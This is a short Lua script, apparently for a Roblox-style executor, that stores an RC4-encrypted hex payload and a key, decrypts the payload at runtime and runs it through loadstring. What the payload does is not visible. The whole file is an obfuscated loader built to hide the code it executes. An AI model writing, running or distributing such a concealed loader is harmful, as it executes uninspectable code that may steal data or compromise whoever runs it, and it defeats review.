--[[ ⚓ El Capitan on top ]]
local k="e338e2a7100c2a36a4823582d72c05c86c8a3763697ef75cca1efc73b793b720"
local d="f0c8b3f1466b826fbec166bac5562a73ae3516cc5873199642d8425a3482be97a3bd3b778f9315a5c3c182ab7da0f13f84026e19c4ecebf7b4e80152fdab1729659d99749f5c4fbe867a2bb4f09fd3895f25e4651ca9ba7e8a2878493dc95efd35e4a8851f035e93463295a151bbb7124f5f96727a163cf2ba4c71670e1b470d3b6314d4171640570bb8e2bc818f1cb8d5f0e1aa34d533a8375d3dfab0052cab1d407a2e118288546e93d0798339db65f1c52b9b4a0829e51c66f32a5819573d73e43ccab81279beefbbb21910966cd39180ede47bead23ce5d39a52760f27cf31a09309ca49846ca2ca560583cf40d8ec813e0bd526372a0ce454dce328c5c6454715d7cbd4ef3172eae979836a0436f58c6627327136bc22011bdbe74140adf20c8cad12aee786aa3d7897c7fa4f37237d1f2b82ec0cda811ad77489d92046a1a7b77be8c9531e0130975a56d94ba90c7d7b6af32380a94f7e436642f8570dc861861fc2605884f283e8b9fcdffb33b500b1451892db83ccdbec504ea3373acf78623ad8a549d00aa83eba8229f5045ad00d707efe2fcbc5a419db303fdb34060c35e9dc5c9bbf6461d64c8b56608b1110ba252afed0a8f3eda78d7d058b000f7481ff5f074d3e99716babfe7d387ceb65b97c0b418579eb351e3e98ec1ddbd4fbd12d1f5318e1ebdbe29150f761f652732465700ace974b5b2541b2338ce6319b6cb38df731b9c70b8d872e9ee12b0bf03b4a27c19225932b7329bfe861953b716659c171f3156fa33e2be1d1"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
